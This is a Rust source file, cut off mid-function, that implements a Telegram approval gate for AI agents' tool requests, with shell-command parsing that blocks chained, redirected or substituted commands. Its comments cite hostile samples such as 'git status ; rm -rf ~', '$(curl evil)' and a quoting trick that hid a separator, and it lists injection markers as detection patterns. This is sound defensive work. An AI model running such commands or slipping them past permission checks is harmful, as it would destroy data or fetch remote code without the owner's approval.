
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use async_trait::async_trait;
use serde_json::json;
use teloxide::prelude::*;
use tokio::sync::{oneshot, Mutex};
use tracing::{info, warn};

use crate::bot::permissions::{path_inside, UnrestrictedAgents};
use crate::permissions::{Decision, Permission, PermissionStore, ToolKind, ToolRequest};

/// How long a request lingers past its oneshot so a *late* button click
/// (after the dispatcher's approval already timed out to DenyOnce) can
/// still persist an AllowAlways / DenyAlways whitelist rule. Comfortably
/// longer than the 1h approval timeout; bounded by a sweep on each new
/// register so the map can't grow without limit.
const RETAIN_WINDOW: Duration = Duration::from_secs(24 * 3600);

/// Shared pending-approvals registry. Cheap to clone (Arc); pass by
/// value when wiring through `BotServices`.
#[derive(Clone)]
pub struct ApprovalPool {
    pending: Arc<Mutex<HashMap<String, oneshot::Sender<Decision>>>>,
    retained: Arc<Mutex<HashMap<String, (Instant, ToolRequest)>>>,
    next_id: Arc<AtomicU64>,
}

impl ApprovalPool {
    /// Build an empty pool.
    pub fn new() -> Self {
        Self {
            pending: Arc::new(Mutex::new(HashMap::new())),
            retained: Arc::new(Mutex::new(HashMap::new())),
            next_id: Arc::new(AtomicU64::new(1)),
        }
    }

    /// Allocate a fresh approval id (returned to the caller so it can
    /// embed the id in callback_data).
    pub fn next_id(&self) -> String {
        // Mod with epoch ns to keep ids unique-ish across kage restarts.
        // 9 digits stays well under TG's 64-byte callback_data limit
        // even when wrapped in the full `appr:<id>:<action>` envelope.
        let n = self.next_id.fetch_add(1, Ordering::Relaxed);
        format!("{n:09}")
    }

    /// Register a oneshot sender for `id` and retain a copy of `req` so a
    /// late click (after this approval times out) can still persist a
    /// whitelist rule. Returns the receiver caller should `.await` until
    /// the admin clicks a button.
    pub async fn register(&self, id: String, req: &ToolRequest) -> oneshot::Receiver<Decision> {
        let (tx, rx) = oneshot::channel();
        self.pending.lock().await.insert(id.clone(), tx);
        let mut retained = self.retained.lock().await;
        let now = Instant::now();
        retained.retain(|_, (t, _)| now.duration_since(*t) < RETAIN_WINDOW);
        retained.insert(id, (now, req.clone()));
        rx
    }

    /// Resolve a pending approval. Returns `true` if the id was found
    /// and the receiver still alive; `false` otherwise (caller can
    /// silently drop the click — message already timed out or duplicate
    /// click).
    pub async fn resolve(&self, id: &str, decision: Decision) -> bool {
        let Some(tx) = self.pending.lock().await.remove(id) else {
            return false;
        };
        // In-time click: `request_and_apply` persists the decision itself,
        // so drop the retained copy — no late click should double-apply it.
        self.retained.lock().await.remove(id);
        tx.send(decision).is_ok()
    }

    /// The request behind `id`, without consuming it — lets the button
    /// handler say *what* a click remembered before it resolves the wait.
    pub async fn peek_request(&self, id: &str) -> Option<ToolRequest> {
        self.retained.lock().await.get(id).map(|(_, req)| req.clone())
    }

    /// Drop a pending entry without resolving — used when the awaiter
    /// times out. Keeps the retained request so a late whitelist click
    /// after the timeout can still persist a rule via [`take_retained`].
    pub async fn cancel(&self, id: &str) {
        self.pending.lock().await.remove(id);
    }

    /// Take the retained request for a *late* (post-timeout) button click.
    /// Returns `None` if the id was never registered, already consumed by
    /// an in-time [`resolve`], or swept for age. Removes the entry so a
    /// second click no-ops.
    pub async fn take_retained(&self, id: &str) -> Option<ToolRequest> {
        self.retained.lock().await.remove(id).map(|(_, req)| req)
    }
}

impl Default for ApprovalPool {
    fn default() -> Self {
        Self::new()
    }
}

/// Parsed approval-callback payload.
///
/// Wire format: `appr:<id>:<action>` where `<action>` is one of:
/// - `ao` — allow once
/// - `aa` — allow always
/// - `do` — deny once
/// - `da` — deny always
///
/// Compact two-letter codes keep callback_data well under TG's 64-byte
/// cap even with a 9-digit id.
#[derive(Debug, PartialEq, Eq, Clone)]
pub struct ApprovalCallback {
    pub id: String,
    pub decision: Decision,
}

impl ApprovalCallback {
    /// Serialize for `InlineKeyboardButton::callback_data`.
    pub fn to_data(&self) -> String {
        let action = match self.decision {
            Decision::AllowOnce => "ao",
            Decision::AllowAlways => "aa",
            Decision::DenyOnce => "do",
            Decision::DenyAlways => "da",
        };
        format!("appr:{}:{}", self.id, action)
    }

    /// Parse `callback_data` from TG. Returns `None` for anything that
    /// isn't an approval callback — caller treats as not-ours.
    pub fn from_data(data: &str) -> Option<Self> {
        let rest = data.strip_prefix("appr:")?;
        // From the right so an id containing `:` (won't happen — we
        // generate digits-only — but defensive) doesn't fool us.
        let (id, action) = rest.rsplit_once(':')?;
        if id.is_empty() {
            return None;
        }
        let decision = match action {
            "ao" => Decision::AllowOnce,
            "aa" => Decision::AllowAlways,
            "do" => Decision::DenyOnce,
            "da" => Decision::DenyAlways,
            _ => return None,
        };
        Some(Self {
            id: id.to_string(),
            decision,
        })
    }
}

const DEFAULT_APPROVAL_WAIT: Duration = Duration::from_secs(12 * 60 * 60);

/// Safety timeout: drop the approval if the admin doesn't click within
/// this window. Returns [`Decision::DenyOnce`] (safe default) so the
/// dispatcher backs off cleanly. Override with `KAGE_APPROVAL_TIMEOUT_SECS`.
///
/// The turn that asked waits with it: [`request_and_apply`] holds the turn's
/// clock for as long as the card is up, so the turn limit cannot expire first.
fn approval_timeout() -> Duration {
    approval_timeout_from(std::env::var("KAGE_APPROVAL_TIMEOUT_SECS").ok().as_deref())
}

fn approval_timeout_from(configured: Option<&str>) -> Duration {
    configured
        .and_then(|s| s.parse::<u64>().ok())
        .map(Duration::from_secs)
        .unwrap_or(DEFAULT_APPROVAL_WAIT)
}

/// "12 小時" / "45 分鐘" — the wait as a person would say it.
fn spoken_wait(wait: Duration) -> String {
    let minutes = wait.as_secs() / 60;
    if minutes >= 60 && minutes % 60 == 0 {
        format!("{} 小時", minutes / 60)
    } else {
        format!("{minutes} 分鐘")
    }
}

/// Why a card stopped waiting without an answer.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Unanswered {
    /// Nobody pressed anything for [`approval_timeout`].
    Expired,
    /// The card could not be put on screen.
    Undelivered,
    /// The user pressed ⏹ on the turn that asked.
    TurnStopped,
}

/// Vendor-neutral entry point a dispatcher uses to gate one of its
/// tool requests. The default implementation
/// ([`DefaultApprovalGate`]) checks the [`PermissionStore`], surfaces
/// a TG approval prompt on [`Permission::Ask`], and writes the
/// decision back to the store.
///
/// Dispatchers don't need to know about TG, the store, or the pool —
/// they just hand a [`ToolRequest`] to the gate and trust whatever
/// [`Decision`] comes back.
#[async_trait]
pub trait ApprovalGate: Send + Sync {
    /// Resolve a tool request to a decision. Allow* means proceed,
    /// Deny* means back off.
    async fn check_and_approve(&self, req: ToolRequest) -> Decision;

    /// Whether a stored answer forbids `agent` something on `vendor`. Only
    /// kage knows those: a vendor's own reviewer would not look them up.
    async fn has_denials(&self, agent: &str, vendor: &str) -> bool;
}

pub struct DefaultApprovalGate {
    pool: ApprovalPool,
    store: PermissionStore,
    bot: crate::bot::outbound::Tg,
    chat_id: i64,
    /// Per-agent forum thread target. `None` value = General topic
    /// (no `message_thread_id` in the TG send call). Missing key =
    /// agent not registered → fall back to General too.
    agent_targets: Arc<HashMap<String, Option<i32>>>,
    /// Per-agent cwd (the agent's own repo). Used by the kage-side
    /// cwd-inside fast-path. Missing key → cwd check is skipped for
    /// that agent and the request flows to the store.
    agent_cwd: Arc<HashMap<String, PathBuf>>,
    /// Agents that bypass both the cwd check and the YAML lookup —
    /// every request returns [`Decision::AllowOnce`] immediately.
    unrestricted: Arc<UnrestrictedAgents>,
}

impl DefaultApprovalGate {
    /// Build a gate wired to live TG.
    ///
    /// `agent_cwd` maps agent name → absolute cwd path; pass an empty
    /// map to disable the cwd fast-path. `unrestricted` lists agent
    /// names that should bypass all checks; pass
    /// [`UnrestrictedAgents::default()`] to disable.
    pub fn new(
        pool: ApprovalPool,
        store: PermissionStore,
        bot: crate::bot::outbound::Tg,
        chat_id: i64,
        agent_targets: HashMap<String, Option<i32>>,
        agent_cwd: HashMap<String, PathBuf>,
        unrestricted: UnrestrictedAgents,
    ) -> Self {
        Self {
            pool,
            store,
            bot,
            chat_id,
            agent_targets: Arc::new(agent_targets),
            agent_cwd: Arc::new(agent_cwd),
            unrestricted: Arc::new(unrestricted),
        }
    }
}

/// How a cwd-scoped git command was recognised — used only to label the
/// auto-allow info log so a later reader can tell bare git from a shell wrapper.
#[derive(Debug, PartialEq, Eq, Clone, Copy)]
enum GitShape {
    /// A raw `git …` invocation (no shell wrapper).
    Bare,
    /// A `bash -lc "git …"` / `sh -c "git …"` style wrapper.
    ShellWrapped,
}

fn is_cwd_scoped_git(tool: &ToolKind, _agent_cwd: &Path) -> Option<GitShape> {
    let ToolKind::Shell { pattern } = tool else {
        return None;
    };
    let cmd = pattern.trim();

    // Case 1: shell wrapper (`bash -lc "<inner>"`, `sh -c '<inner>'`, …).
    // Unwrap to the inner command line, then apply the same safety rules.
    if let Some(inner) = unwrap_shell_command(cmd) {
        return if safe_cwd_scoped_git(&inner) {
            Some(GitShape::ShellWrapped)
        } else {
            None
        };
    }

    // Case 2: bare git (no shell wrapper).
    if safe_cwd_scoped_git(cmd) {
        Some(GitShape::Bare)
    } else {
        None
    }
}

/// Recognise `bash -lc "<inner>"` / `bash -c "<inner>"` / `sh -c "<inner>"` /
/// `sh -lc "<inner>"` and return the unquoted `<inner>` string.
///
/// Only the four exact prefixes above are accepted — anything else (extra
/// flags, a different shell, no quoting) returns `None` and the caller falls
/// back to the bare-git path (which will also reject it). The inner argument
/// must be the *entire* remainder wrapped in one matching pair of single or
/// double quotes; trailing tokens after the closing quote disqualify it (that
/// would smuggle a second argument past the inner-command safety checks).
/// The only programs [`unwrap_shell_command`] accepts as "a shell running the
/// quoted command". Anything else that is named bash or sh is not opened.
const TRUSTED_SHELLS: [&str; 6] = [
    "bash", "sh", "/bin/bash", "/bin/sh", "/usr/bin/bash", "/usr/bin/sh",
];

pub(crate) fn unwrap_shell_command(cmd: &str) -> Option<String> {
    let cmd = cmd.trim_start();
    let (shell_tok, after_shell) = cmd.split_once(char::is_whitespace)?;
    if !TRUSTED_SHELLS.contains(&shell_tok) {
        return None;
    }
    // Next token = the command flag: exactly `-lc` or `-c` (login/command).
    let (flag, rest) = after_shell.trim_start().split_once(char::is_whitespace)?;
    if flag != "-lc" && flag != "-c" {
        return None;
    }
    let rest = rest.trim_start();

    let quote = rest.chars().next()?;
    if quote != '"' && quote != '\'' {
        return None;
    }
    let body = &rest[quote.len_utf8()..];
    let mut close = None;
    let mut escaped = false;
    for (idx, c) in body.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        // 單引號內沒有跳脫（shell 語意），雙引號內才有。
        if c == '\\' && quote == '"' {
            escaped = true;
            continue;
        }
        if c == quote {
            close = Some(idx);
            break;
        }
    }
    let close = close?;
    if !body[close + quote.len_utf8()..].trim().is_empty() {
        return None;
    }
    // 解包後還原成內層 shell 真正收到的樣子——安全檢查必須看到跟 shell 一樣的東西。
    let inner = &body[..close];
    if quote == '"' {
        unescape_double_quoted(inner)
    } else {
        Some(inner.to_string())
    }
}

fn unescape_double_quoted(body: &str) -> Option<String> {
    let mut out = String::with_capacity(body.len());
    let mut chars = body.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\\' => match chars.peek().copied() {
                Some(next @ ('"' | '\\' | '$' | '`')) => {
                    chars.next();
                    out.push(next);
                }
                Some('\n') => {
                    chars.next();
                }
                _ => out.push('\\'),
            },
            '$' | '`' => return None,
            other => out.push(other),
        }
    }
    Some(out)
}

/// The old check scanned the raw string for `"\n"` and rejected the whole
/// command. But that newline is **inside a quoted argument** — it is data the
/// shell hands to git, not a statement separator. Scanning raw text cannot tell
/// those apart, so the one command this job runs every single night could never
/// be auto-allowed. That is why it asked nightly no matter how many times the
/// allow-list was adjusted: the list was never the problem, the matching was.
///
/// # The distinction that matters for safety
///
/// Single and double quotes are NOT equivalent, and treating them as such would
/// turn this fix into a hole:
///
/// | inside | `;` `|` `>` `&` newline | `$(` `` ` `` `${` |
/// |---|---|---|
/// | `'single'` | inert | **inert** |
/// | `"double"` | inert | **still expanded** |
///
/// So double-quoted spans are masked only for the control characters; command
/// substitution inside them stays visible to the scanner and is still rejected.
///
/// Returns `None` for an unterminated quote — a command we cannot parse is a
/// command we must not auto-allow.
/// True when `cmd` is one plain command — no separators, redirects, pipes,
/// substitutions or newlines outside quotes.
///
/// Used by the per-agent YAML matcher ([`crate::permissions`]) to decide whether
/// a stored rule is allowed to speak for a command at all. Without it the
/// matcher compares a rule against the *start* of the command string and stops
/// looking, so `git status ; rm -rf ~` inherits whatever `"git status"` says.
///
/// Deliberately stricter than [`safe_cwd_scoped_git`]: that one accepts `&&`
/// because it then re-checks every segment is plain git. The YAML matcher does
/// no such per-segment check, so here `&&` is a reject too.
///
/// Returns false for anything unparseable — a command we cannot read is a
/// command no rule may auto-decide.
pub(crate) fn is_single_simple_command(cmd: &str) -> bool {
    let Some(masked) = mask_quoted(cmd) else {
        return false;
    };
    const CONTROL: [&str; 12] = [
        ";", "|", "&", "\n", "\r", ">", "<", "$(", "`", "${", "$IFS", "(",
    ];
    !CONTROL.iter().any(|m| masked.contains(m))
}

fn mask_quoted(cmd: &str) -> Option<String> {
    let mut out = String::with_capacity(cmd.len());
    let mut chars = cmd.chars().peekable();
    // True where bash would begin a new word — the only place a `#` opens a
    // comment.
    let mut word_start = true;
    while let Some(c) = chars.next() {
        let at_word_start = word_start;
        word_start = false;
        match c {
            // Outside quotes a backslash escapes the next character; keep both
            // so `\;` is not mistaken for a separator.
            '\\' => {
                out.push('_');
                if chars.next().is_some() {
                    out.push('_');
                }
            }
            '#' if at_word_start => {
                out.push('_');
                while chars.peek().is_some_and(|n| *n != '\n') {
                    chars.next();
                    out.push('_');
                }
            }
            // ANSI-C quoting `$'…'`: unlike `'…'` a backslash escapes the next
            // character, so `$'\''` is one quote character and the span ends
            // at the third `'`, not the second (same review: `ls $'\'' ; id #'`
            // hid the `;`).
            '$' if chars.peek() == Some(&'\'') => {
                chars.next();
                out.push_str("__");
                let mut closed = false;
                while let Some(q) = chars.next() {
                    if q == '\\' {
                        out.push('_');
                        if chars.next().is_some() {
                            out.push('_');
                        }
                        continue;
                    }
                    if q == '\'' {
                        closed = true;
                        break;
                    }
                    out.push('_');
                }
                if !closed {
                    return None;
                }
                out.push('_');
            }
            '\'' => {
                out.push('_');
                let mut closed = false;
                for q in chars.by_ref() {
                    if q == '\'' {
                        closed = true;
                        break;
                    }
                    // Single quotes are fully inert — mask everything.
                    out.push('_');
                }
                if !closed {
                    return None;
                }
                out.push('_');
            }
            '"' => {
                out.push('_');
                let mut closed = false;
                while let Some(q) = chars.next() {
                    if q == '\\' {
                        out.push('_');
                        if chars.next().is_some() {
                            out.push('_');
                        }
                        continue;
                    }
                    if q == '"' {
                        closed = true;
                        break;
                    }
                    // Control characters are inert inside double quotes, but
                    // `$(`, backtick and `${` are NOT — leave those visible so
                    // the injection scan still catches them.
                    // Keep every character the `$(`, `${` and backtick
                    // markers are built from — masking the `(` would turn
                    // `$(curl evil)` into `$_curl evil_` and slip past the
                    // scan. Caught by
                    // `command_substitution_inside_double_quotes_is_still_refused`.
                    out.push(match q {
                        '$' | '`' | '(' | '{' => q,
                        _ => '_',
                    });
                }
                if !closed {
                    return None;
                }
                out.push('_');
            }
            other => {
                out.push(other);
                word_start = other.is_whitespace() || ";&|()<>".contains(other);
            }
        }
    }
    Some(out)
}

fn safe_cwd_scoped_git(cmd: &str) -> bool {
    let cmd = cmd.trim();
    if cmd.is_empty() {
        return false;
    }

    // Everything below inspects the MASKED command, where quoted spans have
    // been blanked out (see `mask_quoted`). A newline or `;` that only exists
    // inside a `-m "…"` argument is data and must not disqualify the command;
    // one outside quotes still must. An unparseable command is not auto-allowed.
    let Some(cmd) = mask_quoted(cmd) else {
        return false;
    };
    let cmd = cmd.as_str();

    let without_and = cmd.replace("&&", "");
    let injection_markers = [
        "$(", "`", ">", "<", ";", "|", "&", "\r", "$IFS", "${",
    ];
    if injection_markers.iter().any(|m| without_and.contains(m)) {
        return false;
    }

    // Rule 1 + 2 + 3: every `&&`- or newline-separated segment must be plain
    // cwd-scoped git. (`||` was already rejected above via the `|` marker.)
    let redirects = [
        " -C ", " -C=", " --git-dir ", " --git-dir=", " --work-tree ", " --work-tree=",
    ];
    let mut saw_segment = false;
    let mut saw_git = false;
    for seg in cmd.split("&&").flat_map(|s| s.split('\n')) {
        let seg = seg.trim();
        // A trailing/leading `&&`, blank line or empty segment means
        // malformed chaining.
        if seg.is_empty() {
            return false;
        }
        saw_segment = true;
        let is_git = seg == "git" || seg.starts_with("git ");
        saw_git |= is_git;
        if !is_git && !is_read_only_companion(seg) {
            return false;
        }
        if !is_git {
            // Companions carry no git-retargeting flags to check, and the
            // whole-string injection scan above already cleared them.
            continue;
        }
        // Pad so a leading `-C` (`git -C /x`) is caught by the space-delimited
        // needle even though there's no space *before* it in the raw segment.
        let padded = format!(" {seg} ");
        if redirects.iter().any(|r| padded.contains(r)) {
            return false;
        }
    }
    // At least one segment must actually be git, so the "cwd-scoped git"
    // label on the auto-allow stays true. A chain of pure companions is not
    // this rule's business and falls through to Ask.
    saw_segment && saw_git
}

fn is_read_only_companion(seg: &str) -> bool {
    const COMPANIONS: [&str; 6] = ["wc", "ls", "du", "echo", "true", "test"];
    COMPANIONS
        .iter()
        .any(|c| seg == *c || seg.starts_with(&format!("{c} ")))
}

#[async_trait]
impl ApprovalGate for DefaultApprovalGate {
    async fn has_denials(&self, agent: &str, vendor: &str) -> bool {
        // An unrestricted agent is never held to the store.
        !self.unrestricted.contains(agent) && self.store.has_denials(agent, vendor).await
    }

    async fn check_and_approve(&self, req: ToolRequest) -> Decision {
        // 0. Merge lock. Decided before every auto-allow below, so an agent
        //    that is otherwise never asked is refused as well, and no stored
        //    "always allow" can speak for it. Refused once, nothing stored:
        //    the list is fixed and is asked again every time.
        if let Some(action) = crate::bot::merge_lock::controlled_in(&req.tool) {
            warn!(
                target: "kage::bot::approval",
                agent = %req.agent,
                vendor = %req.vendor,
                request = %tool_summary(&req.tool),
                action = ?action,
                "kage-layer refuse: merge lock"
            );
            return Decision::DenyOnce;
        }
        if self.unrestricted.contains(&req.agent) {
            info!(
                target: "kage::bot::approval",
                agent = %req.agent,
                vendor = %req.vendor,
                "kage-layer auto-allow: unrestricted agent"
            );
            return Decision::AllowOnce;
        }
        // 2. Kage-layer cwd-inside fast-path. Only meaningful for path
        //    operations — shell / web_search / other still go through
        //    the store. When the YAML has no rule for the target, this
        //    prevents the agent's own memory write from being blocked
        //    by the default Ask → timeout → DenyOnce path.
        if let Some(cwd) = self.agent_cwd.get(&req.agent) {
            let path = match &req.tool {
                ToolKind::FileRead { path } => Some(path.as_str()),
                ToolKind::FileWrite { path } => Some(path.as_str()),
                _ => None,
            };
            if let Some(p) = path {
                if path_inside(p, cwd) {
                    info!(
                        target: "kage::bot::approval",
                        agent = %req.agent,
                        vendor = %req.vendor,
                        path = %p,
                        "kage-layer auto-allow: path inside agent cwd"
                    );
                    return Decision::AllowOnce;
                }
            }
        }
        // 2b. Kage-layer cwd-scoped git fast-path. A codex thread's cwd IS the
        //     agent's own memory repo, so a plain `git` command (commit / push /
        //     add / status / …) only ever touches that repo. Auto-allow it so
        //     the nightly maintenance job's `git push` doesn't hang on a
        //     half-asleep-owner TG approval → timeout → DenyOnce. Only applies
        //     when we actually have a cwd binding for this agent (so it's gated
        //     on the ephemeral agent-identity fix landing too). Commands that
        //     can retarget git outside cwd (`-C` / `--git-dir` / `--work-tree`)
        //     are excluded by `is_cwd_scoped_git` and fall through to Ask.
        if let Some(cwd) = self.agent_cwd.get(&req.agent) {
            if let Some(shape) = is_cwd_scoped_git(&req.tool, cwd) {
                let form = match shape {
                    GitShape::Bare => "auto-allow: cwd-scoped git (bare)",
                    GitShape::ShellWrapped => "auto-allow: cwd-scoped git (shell-wrapped)",
                };
                info!(
                    target: "kage::bot::approval",
                    agent = %req.agent,
                    vendor = %req.vendor,
                    "kage-layer {form}"
                );
                return Decision::AllowOnce;
            }
        }
        let (permission, rule) = self.store.check_rule(&req).await;
        let decided = match permission {
            Permission::Allow => Some(Decision::AllowOnce),
            Permission::Deny => Some(Decision::DenyOnce),
            Permission::Ask => None, // need TG prompt
        };
        if let Some(decision) = decided {
            let (layer, key) = rule
                .map(|r| (r.layer, r.key))
                .unwrap_or(("default", String::new()));
            info!(
                target: "kage::bot::approval",
                agent = %req.agent,
                vendor = %req.vendor,
                request = %tool_summary(&req.tool),
                rule_layer = layer,
                rule = %key,
                decision = ?decision,
                "decided by stored rule — not asking"
            );
            return decision;
        }
        info!(
            target: "kage::bot::approval",
            agent = %req.agent,
            vendor = %req.vendor,
            request = %tool_summary(&req.tool),
            "approval required — surfacing TG prompt"
        );
        // 4. Surface the prompt in the agent's TG thread (so the
        //    conversation owner sees what *this* agent is asking for
        //    in the same context where they were chatting with it).
        let tg_thread = self.agent_targets.get(&req.agent).copied().flatten();
        request_and_apply(
            &self.pool,
            &self.store,
            &self.bot,
            self.chat_id,
            tg_thread,
            req,
        )
        .await
    }
}

/// End-to-end approval flow used by dispatchers:
///
/// 1. Allocate an id + register a oneshot in `pool`.
/// 2. POST a `sendMessage` to TG with the inline approval keyboard
///    attached (4 buttons — ✓ once / ♾ always / ✗ once / 🚫 always).
/// 3. Await the oneshot, bounded by [`approval_timeout`].
/// 4. Apply the user's decision to `store` (persists on "always",
///    session-only on "once").
/// 5. Return the resolved decision to the caller.
///
/// Transient delivery failures retry within the original deadline. On timeout, returns [`Decision::DenyOnce`] so the
/// dispatcher backs off without persisting anything risky.
pub async fn request_and_apply(
    pool: &ApprovalPool,
    store: &PermissionStore,
    bot: &crate::bot::outbound::Tg,
    chat_id: i64,
    thread_id: Option<i32>,
    req: ToolRequest,
) -> Decision {
    let id = pool.next_id();
    let rx = pool.register(id.clone(), &req).await;

    let cards = crate::bot::action_cards::ActionCards::default();
    let mut prompt_id = None;
    let outcome = {
        let refresh_ui = async {
            let mut refresh = crate::bot::prompt_refresh::PromptRefresh::new(std::time::Instant::now());
            let mut unsent_failures=0;
            loop {
                if refresh.due(0, true, std::time::Instant::now()) {
                    match send_approval_message(bot, chat_id, thread_id, &req, &id, prompt_id.is_some(), &cards).await {
                        Ok(next) => {
                            prompt_id = Some(next);
                            unsent_failures=0;
                            refresh.sent(0, std::time::Instant::now());
                            cards.remove_except(bot, chat_id, prompt_id).await;
                        }
                        Err(crate::bot::action_cards::DeliveryError::Permanent) => {
                            // Stop refreshing, but a confirmed card still owns the
                            // original decision/deadline even when new sends are impossible.
                            if prompt_id.is_some() { std::future::pending::<()>().await; }
                            return;
                        },
                        Err(crate::bot::action_cards::DeliveryError::RetryAfter(delay)) => {
                            unsent_failures+=1;
                            // Never block a backend for an hour on an invisible prompt.
                            // A previously confirmed card remains usable during refresh failures.
                            if prompt_id.is_none() && (unsent_failures>=3 || delay>Duration::from_secs(30)) { return; }
                            refresh.failed(std::time::Instant::now());
                            tokio::time::sleep(delay).await;
                        }
                    }
                }
                tokio::time::sleep(Duration::from_secs(1)).await;
            }
        };
        tokio::pin!(refresh_ui);
        // The turn that asked, when it has a control card. While this card is
        // up the turn's own time limit stands still (a card can now wait far
        // longer than a turn may run); ⏹ on the turn withdraws the card.
        let turn = crate::bot::turn_control::current();
        let _waiting_on_a_person = turn.as_ref().map(|turn| turn.hold());
        let turn_stopped = async {
            match &turn {
                Some(turn) => turn.until_cancelled().await,
                None => std::future::pending().await,
            }
        };
        // Refreshing the card must never reset the original decision deadline.
        tokio::select! {
            result = tokio::time::timeout(approval_timeout(), rx) => match result.ok().and_then(Result::ok) {
                Some(decision) => Ok(decision),
                None => Err(Unanswered::Expired),
            },
            _ = &mut refresh_ui => Err(Unanswered::Undelivered),
            _ = turn_stopped => Err(Unanswered::TurnStopped),
        }
    };
    let delivery_failed = outcome == Err(Unanswered::Undelivered);
    let decision = match outcome {
        Ok(d) => {
            let label = decision_note(Some(&req.tool), d);
            if let Some(prompt_id) = prompt_id {
              let _ = tokio::time::timeout(Duration::from_secs(5),
                bot.edit(teloxide::types::ChatId(chat_id), prompt_id,
                    format!("{}\n\n已處理：{label}。按鈕已失效。", approval_prompt(&req)))
                    .reply_markup(teloxide::types::InlineKeyboardMarkup::new(Vec::<Vec<teloxide::types::InlineKeyboardButton>>::new()))).await;
            }
            d
        },
        Err(why) => {
            warn!(
                target: "kage::bot::approval",
                id = %id,
                agent = %req.agent,
                vendor = %req.vendor,
                request = %tool_summary(&req.tool),
                ?why,
                "approval was not answered — defaulting to DenyOnce"
            );
            pool.cancel(&id).await;
            if !delivery_failed { if let Some(prompt_id) = prompt_id {
                expire_approval_message(bot, chat_id, prompt_id, &req, why).await;
            }}
            Decision::DenyOnce
        }
    };

    if delivery_failed { prompt_id=None; }
    cards.remove_except(bot, chat_id, prompt_id).await;
    store.apply_decision(&req, decision).await;
    decision
}

/// What the ♾ button will remember for `tool`.
///
/// One place decides it, and the card, the button, the confirmation text and
/// the store ([`crate::permissions::store::remembered_tool`]) all read the same
/// answer — the person must be able to trust that what the card said is what
/// got stored.
#[derive(Debug, PartialEq, Eq)]
enum Remembers {
    /// Shell command with a kind: every command starting with this prefix.
    Kind(String),
    /// Shell command without one: only this exact string.
    ExactCommand,
    /// Not a shell command: the path / domain / tool itself, as before.
    Target,
}

fn remembers(tool: &ToolKind) -> Remembers {
    match (tool, crate::permissions::kind::kind_of(tool)) {
        (_, Some(kind)) => Remembers::Kind(kind),
        (ToolKind::Shell { .. }, None) => Remembers::ExactCommand,
        (
            ToolKind::FileRead { .. }
            | ToolKind::FileWrite { .. }
            | ToolKind::WebSearch { .. }
            | ToolKind::Other { .. },
            None,
        ) => Remembers::Target,
    }
}

/// Label of the allow-always button.
fn allow_always_label(tool: &ToolKind) -> &'static str {
    match remembers(tool) {
        Remembers::Kind(_) => "♾ 這一類都同意",
        Remembers::ExactCommand => "♾ 這一串都同意",
        Remembers::Target => "♾ 同意 + 加白名單",
    }
}

/// The card line that says, before anyone presses, what ♾ will remember.
fn remember_hint(tool: &ToolKind) -> Option<String> {
    match remembers(tool) {
        Remembers::Kind(kind) => Some(format!(
            "按 ♾ 會記住：`{kind}` 開頭的指令，之後不再問"
        )),
        Remembers::ExactCommand => Some(
            "按 ♾：這個指令沒辦法歸類，只會記住完全相同的這一串".to_string(),
        ),
        Remembers::Target => None,
    }
}

/// What a click did, in words — used for the text a card is frozen to after
/// it is answered. `tool` is `None` when the request is no longer known (a
/// click on a card from before a restart); the text then stays general.
pub fn decision_note(tool: Option<&ToolKind>, decision: Decision) -> String {
    match decision {
        Decision::AllowOnce => "同意一次".to_string(),
        Decision::DenyOnce => "拒絕一次".to_string(),
        Decision::DenyAlways => "永久拒絕（只限完全相同的這一項）".to_string(),
        Decision::AllowAlways => match tool.map(remembers) {
            Some(Remembers::Kind(kind)) => {
                format!("同意，並記住 `{kind}` 開頭的指令之後不再問")
            }
            Some(Remembers::ExactCommand) => {
                "同意，並記住完全相同的這一串（別的寫法還是會問）".to_string()
            }
            Some(Remembers::Target) | None => "同意並加入白名單".to_string(),
        },
    }
}

/// Build the inline keyboard JSON for a pending approval id.
/// Returns the raw `reply_markup` object — embed it in a `sendMessage`
/// body. 4 buttons in 2 rows: Allow once / Allow always above,
/// Deny once / Deny always below.
fn build_keyboard(id: &str, tool: &ToolKind) -> serde_json::Value {
    let mk = |label: &str, decision: Decision| {
        let data = ApprovalCallback {
            id: id.to_string(),
            decision,
        }
        .to_data();
        json!({"text": label, "callback_data": data})
    };
    json!({
        "inline_keyboard": [
            [
                mk("✓ 同意一次", Decision::AllowOnce),
                mk(allow_always_label(tool), Decision::AllowAlways),
            ],
            [
                mk("✗ 拒絕一次", Decision::DenyOnce),
                mk("🚫 永久拒絕", Decision::DenyAlways),
            ],
        ]
    })
}

/// POST the `sendMessage` carrying the approval prompt + keyboard.
/// Returns the tracked message id, or a permanent/retryable delivery failure.
async fn send_approval_message(
    bot: &crate::bot::outbound::Tg,
    chat_id: i64,
    thread_id: Option<i32>,
    req: &ToolRequest,
    id: &str,
    silent: bool,
    cards: &crate::bot::action_cards::ActionCards,
) -> Result<teloxide::types::MessageId, crate::bot::action_cards::DeliveryError> {
    let keyboard: teloxide::types::InlineKeyboardMarkup =
        serde_json::from_value(build_keyboard(id, &req.tool)).expect("approval keyboard is valid");
    let result=cards.send_checked(bot,chat_id,thread_id,approval_prompt(req),keyboard,silent).await;
    if result.is_err() {
        warn!(target: "kage::bot::approval", "approval card delivery failed");
    }
    result
}

/// The line a dead card is frozen with — it must say why it is dead.
fn unanswered_note(why: Unanswered, waited: Duration) -> String {
    match why {
        Unanswered::TurnStopped => "⏹ 這一輪已被中斷，這則不用再回，已自動拒絕。\n按鈕已失效。".to_string(),
        Unanswered::Expired | Unanswered::Undelivered => format!(
            "⏳ 這則已經過期（等了 {}沒有回應），已自動拒絕。\n按鈕已失效——要放行請讓它再問一次。",
            spoken_wait(waited)
        ),
    }
}

async fn expire_approval_message(
    bot: &crate::bot::outbound::Tg,
    chat_id: i64,
    message_id: teloxide::types::MessageId,
    req: &ToolRequest,
    why: Unanswered,
) {
    let text = format!("{}\n\n{}", approval_prompt(req), unanswered_note(why, approval_timeout()));
    let _ = bot
        .edit(teloxide::types::ChatId(chat_id), message_id, text)
        .reply_markup(teloxide::types::InlineKeyboardMarkup::new(
            Vec::<Vec<teloxide::types::InlineKeyboardButton>>::new(),
        ))
        .await;
}

fn tool_summary(tool: &ToolKind) -> String {
    match tool {
        ToolKind::Shell { pattern } => format!("shell: {pattern}"),
        ToolKind::FileRead { path } => format!("file_read: {path}"),
        ToolKind::FileWrite { path } => format!("file_write: {path}"),
